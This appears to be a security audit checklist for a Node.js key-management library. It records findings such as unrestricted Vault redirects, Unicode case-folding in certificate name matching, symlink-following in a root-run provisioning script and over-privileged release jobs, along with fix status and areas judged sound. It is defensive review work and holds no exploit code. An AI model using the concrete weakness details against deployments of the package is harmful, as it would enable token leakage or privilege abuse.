- [x] **H7. Opt-in Vault redirects have no host restriction.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): a new `redirectHosts` option; a redirect is followed only to the address's own host or one it names. `client.ts:663-699`. With
  `followRedirects`, the token, namespace, MFA credentials and body go to whatever https host the
  `Location` names. Documented and off by default; downgrades and non-loopback http are blocked; at
  most one redirect. Consider an allow-list or a same-host option.
- [x] **H8. DN matching folds more than ASCII and tolerates bad encodings.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): a character is upper-cased only when the result is one character and stays on the same side of ASCII (so `ı` and `ſ` never match `I` and `S`, as .NET's OrdinalIgnoreCase would have them, while `é` still matches `É`); UTF-8 is decoded with `fatal: true`; a UniversalString code point above 0x10FFFF or a surrogate is a `DerError`.
  `packages/options-certificate/src/dn.ts:57-65, 149, 162-166`.
  - A certificate CN `apı.example.com` (dotless ı, U+0131) matches a configured `CN=api.example.com`.
  - Invalid UTF-8 decodes to U+FFFD and matches a configured U+FFFD.
  - A UniversalString code point above 0x10FFFF throws `RangeError`, not `DerError`.
  - Fix: fold ASCII only (or require an exact round-trip), decode with
    `new TextDecoder('utf-8', { fatal: true })`, range-check code points.
- [x] **H9. Release job privileges.** Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`): build and pack run without `id-token`; the attest and publish jobs download the tarballs and check each `.sha256` first; npm is installed with its integrity checked. Untested on GitHub until a pre-release runs.
  - `release.yml:159-196`: the job holding `id-token: write` and `attestations: write` runs `npm ci`,
    `node-gyp` and `tsc`. A compromised locked dev dependency would run with the ability to mint the
    npm OIDC token. Build and pack in a job without `id-token`, then attest and publish in a job that
    only downloads, verifies and signs. The add-on compile at 194–195 isn't needed for packing.
  - `release.yml:249-283`: verify each tarball's `.sha256` before `npm publish`.
  - `release.yml:266`: `npm install --global "npm@$NPM_VERSION"` has no integrity pin. Install from
    the registry tarball URL and check its hash.
- [x] **H10. Untagged N-API externals in all three add-ons.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): every external is tagged (`napi_type_tag_object`) and checked before it is cast: the library, the open file, and the certificate add-on's key, Windows certificate and macOS identity. Checked on macOS: a keychain identity handle given where a key handle belongs, or to native-interop's `unload`, is refused with a `TypeError`.
  - `native-interop/native/hkdfguard_native.c:177-184`
  - `securefile/native/hkdfguard_securefile.c:330-344, 540-555`
  - `options-certificate/native/hkdfguard_certificate.c:202-209, 531-538, 794-801`

  Any `napi_external` is accepted and cast. Only code already in the process can reach this. Use
  `napi_type_tag_object` and `napi_check_object_type_tag`.
- [x] **H11. native-interop ships its provisioning scripts.** Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`), and `scripts/check.sh` refuses a package that ships one. `packages/native-interop/package.json`
  `"files"` includes `"scripts"`, so the provisioning scripts (run with `sudo` or elevated) land in
  every consumer's `node_modules`. Narrow it to `"scripts/build-addon.js"`, or move the provisioning
  scripts out of the package.
- [x] **H12. Linux provisioning script trusts the TPM key directory without checking it.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): `check_key_dir` requires `${KEY_DIR}` root-owned, not a link and not group- or other-writable; `check_key_file` refuses a link or non-file before `shred`, `rm` or `chgrp -h`; `--remove` runs the package checks and these before retiring, and deletes `${tests_dir}` only in a root-only key file root and when the sudo user owns it. Exercised in a Debian container; not run on a TPM host.
  `scripts/provision-linux-test-key.sh:159-160` (`shred -u` / `rm -f`) and 316–318 (`stat` /
  `chgrp`) run as root on `${KEY_DIR}/${svc}.tpmauth` and follow symlinks.
  - Safe with the packaged `root:hkdfguard 0750`. If the directory were ever group-writable, a member
    could have root shred or chgrp an arbitrary file.
  - Fix: assert root ownership and no group or other write (as lines 363–365 do for the key-file
    root), use `chgrp -h`, and refuse symlinks.
  - Also: `--remove` deletes `${tests_dir}` before the package-checksum preflight, and without the
    ownership check the provisioning path has.
- [x] **H13. Smaller items in the crypto core and caches.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`), each with a test: keyVersion is an int32 in both places; `withSpan` returns the operation's own outcome whatever the tracer returns (a test tracer that drops or skips the callback); key-file paths are normalised before the algorithm map, and `\\?\` and `\\.\` refused; `decrypt` wipes `result` in a catch in both providers; native `encrypt` has the overlap check; `keyFiles` keys must match `/^-?\d+$/`; `ProtectedCache.#write` wipes in `finally`; `prepareFolder` refuses group-writable folders and checks every folder above; Google's CRC32C is required with a non-empty payload; `COM0`, `LPT0` and the superscript forms are refused.
  - `PipelineDataProtector` never validates `keyVersion`
    (`packages/cryptoprovider-managed/src/pipeline.ts:87-91`, `packages/dek/src/format.ts:42`).
    2³¹, 1.5 or `NaN` write values no reader accepts. That fails closed, but only after the DEK has
    been delivered. Require a 32-bit integer in the constructor and in `DefaultFormatProvider.format`.
  - `withSpan` returns the tracer's return value, not the operation's
    (`packages/diagnostics/src/telemetry.ts:109`). A tracer wrapper that drops the callback's result
    makes `encrypt` and `decrypt` silently return `undefined`. Return `ran.outcome` when set.
  - Key-file path aliases get past the "same key file twice" and "one DEK, one algorithm" guards
    (`packages/native/src/factory.ts:17-20, 93-122`, `packages/dek/src/build.ts:138-145`).
    `isFullyQualified` accepts `\\?\C:\…`, and `openKeyFile` doesn't `path.resolve`. Refuse `\\?\`
    and `\\.\`, and normalise before `mapKey`. Unconfirmed whether the native library accepts `\\?\`.
  - `CryptoProvider.decrypt`'s "zeroes `result` when it fails" isn't met on every path. Managed:
    `provider.ts:99-103`, `session.ts:249-286`. Native: `packages/native/src/provider.ts:180-189`. Wipe
    in a catch.
  - `NativeCryptoProvider.encrypt` has no plaintext/value overlap check
    (`packages/native/src/provider.ts:139-169`); the managed session has one.
  - `KeyRingConfig.keyFiles` keys go through `Number(v)` (`packages/dek/src/build.ts:125`), so `""`,
    `"0x10"`, `"1e2"` and `" 7 "` are accepted. Require `/^-?\d+$/`.
  - `ProtectedCache.#write` (`packages/cache/src/cache.ts:97`): with a non-string name,
    `cacheMatchKey` throws before `encrypt`, so `plaintext` isn't zeroed. Use try/finally.
  - Pipeline `prepareFolder` (`packages/pipeline/src/writer.ts:543-559`) doesn't refuse group-writable
    folders and checks only the leaf. The files are name-bound ciphertext, so impact is small.
  - Google CRC32C is checked only when present (`dataCrc32c !== undefined`), in both the cache and
    the writer. Consider requiring it.
  - The Windows device-name filter (`packages/cache/src/filepersecret.ts:13`) omits `COM0` and `LPT0`.
- [ ] **H14. Smaller items in native code, build and platforms.**
  - `binding.gyp` gaps:
    - Windows: no `/Qspectre`, `/CETCOMPAT` or `/sdl`.
    - Linux arm64: no `-mbranch-protection=standard`.
    - macOS: no `-D_FORTIFY_SOURCE` (securefile, and probably all three).
    - All platforms: no `-Wformat -Wformat-security`.
    - native-interop forces `_FORTIFY_SOURCE=2`, which lowers a distro default of 3 and can clash
      with `-Werror`. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** all three add-ons take every flag above; `_FORTIFY_SOURCE` is set in the C source only when the toolchain hasn't set it and the build is optimised. Compiled here for Linux arm64 (gcc -O2, -O0 and with `_FORTIFY_SOURCE=3`), mingw x64, and built on macOS; MSVC not run.
  - A `SharedArrayBuffer`-backed input can change under a synchronous native call
    (`hkdfguard_native.c:372-380`, `binding.ts` `checkCall`). Reject or copy shared views. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** `checkCall` refuses any view of a `SharedArrayBuffer`.
  - macOS: volumes mounted with ownership ignored (`MNT_IGNORE_OWNERSHIP`) aren't refused
    (`hkdfguard_securefile.c:744-762`, `unix.ts:320-330`). Unconfirmed; refuse that flag. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** the add-on reports `MNT_IGNORE_OWNERSHIP` and `verifyLocalMount` refuses it at the file or any folder above; this Mac's own volumes read as keeping owners.
  - Windows `NEVER_TRUSTED` (`packages/securefile/src/windows.ts:62-81`) omits some class-wide SIDs:
    S-1-5-64-10/14/21, S-1-5-80-0, S-1-5-13, S-1-5-32-555, S-1-5-32-547, S-1-5-19/20, S-1-5-1000.
    These matter only if an administrator lists one. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** all ten added to `NEVER_TRUSTED`.
  - Windows RSA store key could be signed with no padding if the key type is mis-derived
    (`options-certificate/src/windows.ts:64-67`, `hkdfguard_certificate.c:278-289`). Fixing LM1
    removes the known way in; also check `NCRYPT_ALGORITHM_GROUP_PROPERTY` against the padding. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** before each NCrypt call the key's `AlgorithmGroup` must be RSA for a padded signature or decryption, and not RSA for ECDSA. Compiled with mingw; not run on Windows.
  - macOS keychain code in `hkdfguard_certificate.c` has never run on a Mac. Check that
    `kSecMatchSearchList` confines the identity search, and that toggling the process-wide
    `SecKeychainSetUserInteractionAllowed` is acceptable. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** reviewed and run on macOS: each keychain's read (login, System) gives exactly the certificates `security find-certificate -a` lists for that file, none from the other, so `kSecMatchSearchList` confines the search. The interaction toggle is process-wide but serialised under a mutex and restored after each call; another add-on using the keychain at that moment would see interaction off for its duration, which is accepted. The opt-in identity round trip (`HKDFGUARD_TEST_MACOS_KEYCHAIN=1`) changes the login keychain and wasn't run.
  - `wide_arg` (`hkdfguard_securefile.c:101`) doesn't check the second conversion's status, and
    `extended_acl` leaks `acl_t` on error paths. OOM only. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** `wide_arg` checks the second conversion and its length; `extended_acl` frees the ACL on every N-API failure.
  - Unchecked N-API statuses in `queue_call` (`hkdfguard_certificate.c:486-499`) on failure paths;
    OOM only. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** `queue_call` settles the promise on every failure after creating it, and deletes the async work; `complete_call` and the value helpers check their statuses.
  - Linux: after `hardenProcess()` or a privilege drop, `/proc/self/environ` becomes root-owned, so a
    Worker that first uses the library afterwards gets `UntrustedError`. Document it in
    `hardening.ts` and the README. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** documented in both.
  - Node's exported OpenSSL may interpose on `libtss2-esys`'s libcrypto symbols
    (`dlopen(path, RTLD_NOW | RTLD_LOCAL)`, `hkdfguard_native.c:238`). Unverified. TCTI modules that
    `tctildr` opens later aren't in the post-load closure walk. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** not run (needs a Linux TPM host). By reading: Node exports its bundled OpenSSL's symbols unversioned, and glibc binds a versioned reference to an unversioned definition found first in the global scope, so `libtss2-esys` loaded `RTLD_LOCAL` likely does resolve libcrypto calls to Node's copy; `RTLD_DEEPBIND` would avoid that. Unverified; the TCTI question is open.
  - Revocation checks fail open by design (`macpolicy.ts:261-266`, `windowspolicy.ts:127-131`).
    Consider a policy switch to require a successful check. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** decision D6: recorded, not built.
  - Certificate store selection is by subject only (`loader.ts:157-205`): no issuer or thumbprint pin
    and no chain, EKU or revocation check. Consider optional `Issuer` and `Thumbprint` options. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** decision D7: optional store `Issuer` and top-level `Thumbprint` (SHA-1 or SHA-256, as .NET's), every pin given must match; a file or Linux certificate is checked against `Thumbprint` after loading. Chain, EKU and revocation checks remain out of scope.
  - No minimum PKCS#12 iteration count (a MAC count of 1 is accepted). **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** a count under 1,000 is refused as unsupported, for the MAC and every derivation.
  - `checkProviderKeyFile` (`options-certificate/src/provider.ts:22, 40-49`) is a deny-list of four
    PEM labels; an allow-list would be tighter. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** only `TSS2 PRIVATE KEY` and `PKCS#11 PROVIDER URI` blocks are accepted.
  - Vault argument errors quote caller input in full (`sender.ts:56, 95, 98`).
    `StaticVaultToken.protect` has no length cap (`token.ts:132-137`). **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** paths are described by their length; `protect` refuses a token over `MAX_TOKEN_LENGTH`.
  - `scripts/check.sh:51-75` hard-codes the packages whose tarballs it checks, while
    `release.yml:207` publishes every non-private workspace. Derive both lists the same way. **Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`).**
  - The generator emits `value.constructor !== undefined` for a spec property named `constructor`,
    which is always true. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** a property every object inherits is read with `Object.hasOwn`; the generated client is unchanged (it has none).
  - Stale names in comments: `src/trustedkeyfile.ts` in the securefile C header;
    `packages/keywrapping-native-v1/...` in `provision-linux-test-key.sh:78`. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** the C header names `src/trustedfile.ts`; the script's marker keeps the old path, now commented as an identifier every port's copy matches, since changing it would make the other ports' scripts treat a Node-written policy as foreign.

---

## Needs checking outside the repo

These couldn't be read from the working tree and decide the severity of M2:

- [ ] `release` environment: required reviewers, self-review prevented, deployment branch/tag rule,
  admin bypass off. **Partly checked (2026-12-22):** one required reviewer, the maintainer, who also
  starts releases. With one reviewer, self-review can't be prevented, so the gate stops a release
  started by anyone else (another collaborator, a leaked token) but not one from the maintainer's
  own account. Accepted for a single-maintainer project. Still to confirm: deployment limited to
  `main`, and admin bypass off.
- [x] Tag ruleset for `v*`. **Set (2026-12-22).** The GitHub Actions app must be on its bypass
  list, since the `github-release` job creates the tag; otherwise that job fails after npm has
  published.
- [ ] No `NPM_TOKEN` secret left in the repo or environment; the old npm automation token revoked.
- [ ] Each npm package's trusted-publisher record, and "disallow tokens" set.
- [ ] Ownership and 2FA policy of the `@runsecure` npm scope.
- [ ] Run `npm audit --omit=dev` and `npm pack --dry-run` on a host with Node 22 and npm 10. The
  review used OSV, which returned no advisories for any of the 163 locked third-party versions.

---

## Found sound

Recorded so the same ground isn't re-reviewed.

- **AEAD:**
  - 12-byte random nonce per encryption, no counters.
  - Tag length pinned to 16 on both cipher and decipher.
  - Length checked before slicing; plaintext released only after `final()`.
  - The ChaCha20-Poly1305 key is derived separately from the AES key.
  - AAD is a single prefixed purpose, so there is no concatenation ambiguity.
- **`enc::v<version>::<base64>`:** canonical version regex within int32 range; strict, canonical
  padded base64 (Node's lenient `Buffer.from` is never relied on); length capped before any work.
- **Key ring:**
  - No use-after-close; versions are monotonic.
  - The 596 h interval fits a 32-bit timer.
  - The encryption budget is exact and counted before encrypting.
  - DEKs come from `randomFillSync` and are wiped on close.
- **README claims:** "no public API accepts a DEK" and "no package that handles key file paths
  imports `fs`" hold. Test hooks aren't in any `exports` map, and test files, test-support code,
  fixtures and test keys don't ship.
- **Native add-ons:** no memory-safety bug found beyond L13.
  - Lengths are capped before int32 casts.
  - Async inputs are copied, and outputs re-validated and wiped.
  - No uninitialised memory reaches JS.
- **Library loading:** verify-then-load by absolute path on every platform.
  - Linux: environment checks, `ld.so --list` with a trusted interpreter, and a post-load DT_NEEDED
    walk.
  - macOS: signature requirement pinned to team and identifier.
  - Windows: signer pinned by root and EKU, `LOAD_LIBRARY_SEARCH_SYSTEM32`, and
    `/DEPENDENTLOADFLAG:0x800`.
- **Trusted files:**
  - Unix: a component-by-component walk from `/`, with links followed only from trusted places.
  - POSIX, macOS and Windows ACLs are evaluated correctly.
  - `ENOENT` is answered only from a trusted place.
  - Every caller reads content only through `readTrustedFile`.
- **Parsers:** DER (depth 32, 4-byte lengths, no trailing data), PEM, the JSON reader (depth 64, no
  object building), the protobuf reader and the ELF, PE and Mach-O readers are all bounds-checked.
  PKCS#12 verifies the MAC in constant time, requires integrity when a password is given, and refuses
  RC2, RC4 and PBMAC1.
- **Vault transport:**
  - https is required.
  - `rejectUnauthorized` is set explicitly, so `NODE_TLS_REJECT_UNAUTHORIZED` has no effect.
  - The token never appears in a URL, log or exception.
  - No header injection.
  - Bodies are capped.
  - Cache and pipeline names are restricted to `[A-Za-z0-9._-]` segments and never follow redirects.
- **Cloud caches:**
  - No global hooks.
  - A per-call capture object, with the answer's name checked against the request.
  - Strict name rules per provider.
  - Bodies are capped.
  - Writers are read-only against the stores, never see the DEK, and `tar.ts` only creates archives.
- **Supply chain:**
  - Actions pinned to full SHAs.
  - No `pull_request_target`.
  - Least-privilege `permissions`.
  - Every `${{ }}` reaches the shell through `env:`.
  - `npm ci --ignore-scripts`.
  - Lockfile entries all from the npm registry with sha512 integrity.
  - No real credentials in the tree or history.
